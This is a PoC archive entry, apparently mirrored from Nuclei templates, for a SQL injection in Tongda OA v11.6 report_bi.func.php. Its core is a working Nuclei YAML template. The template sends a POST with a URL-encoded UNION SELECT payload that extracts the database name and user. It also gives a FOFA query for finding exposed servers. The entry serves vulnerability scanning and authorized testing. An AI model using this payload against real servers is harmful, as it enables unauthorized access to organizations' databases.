---
title: 'tongda-report-func-sqli: Tongda OA v11.6 report_bi.func.php - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-report-func-sqli.yaml
biupoc_url: https://poc.biu.life/ti/zJVDv6d8n1Yek6xN7W1_17kCNjC0Gg_lU34rOX5oJVTJK02IIQMOXF9L6ebm8YqWdYwFaV9aEwP7Z76SzWQTUA99eDH-Vr1K_RDjVH7VJxfivkjvOxjmo43T
references:
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://github.com/D-Haiming/gobypoc/blob/main/TongDa-OA-report_bi.func.php-SQLI.json
- https://github.com/Fu5r0dah/TongdaScan_go
- https://github.com/Yu1e/vuls/blob/main/SQL%20injection%20vulnerability%20exists%20in%20Tongda%20OA.md
---

# tongda-report-func-sqli: Tongda OA v11.6 report_bi.func.php - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zJVDv6d8n1Yek6xN7W1_17kCNjC0Gg_lU34rOX5oJVTJK02IIQMOXF9L6ebm8YqWdYwFaV9aEwP7Z76SzWQTUA99eDH-Vr1K_RDjVH7VJxfivkjvOxjmo43T) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda OA v11.6 report_bi.func.php has a SQL injection vulnerability, and attackers can obtain database information through the vulnerability.

## PoC

```yaml
id: tongda-report-func-sqli

info:
  name: Tongda OA v11.6 report_bi.func.php - SQL injection
  author: SleepingBag945
  severity: high
  description: |
    Tongda OA v11.6 report_bi.func.php has a SQL injection vulnerability, and attackers can obtain database information through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20report_bi.func.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: tongda2000
    product: office_anywhere
    fofa-query: app="TDXK-通达OA"
  tags: tongda,sqli,vuln

http:
  - raw:
      - |
        POST /general/bi_design/appcenter/report_bi.func.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        _POST[dataset_id]=efgh%27-%40%60%27%60%29union+select+database%28%29%2C2%2Cuser%28%29%23%27&action=get_link_info&

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"root@'
          - '"para":'
          - '"td_oa"'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022038bb087a29979439f1068d931838bbbd31e30f37e69dde7f0adc20bd688c4b0602205ad1b1f22e118b3507446537b1272c1a0eb61e96392858ebf811492b985ac27d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-report-func-sqli-tongda-oa-v11-6-report-bi-func-php-sql-injection.yaml`](../../pocs/2025/2025_tongda-report-func-sqli-tongda-oa-v11-6-report-bi-func-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-report-func-sqli.yaml
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://github.com/D-Haiming/gobypoc/blob/main/TongDa-OA-report_bi.func.php-SQLI.json
- https://github.com/Fu5r0dah/TongdaScan_go
- https://github.com/Yu1e/vuls/blob/main/SQL%20injection%20vulnerability%20exists%20in%20Tongda%20OA.md
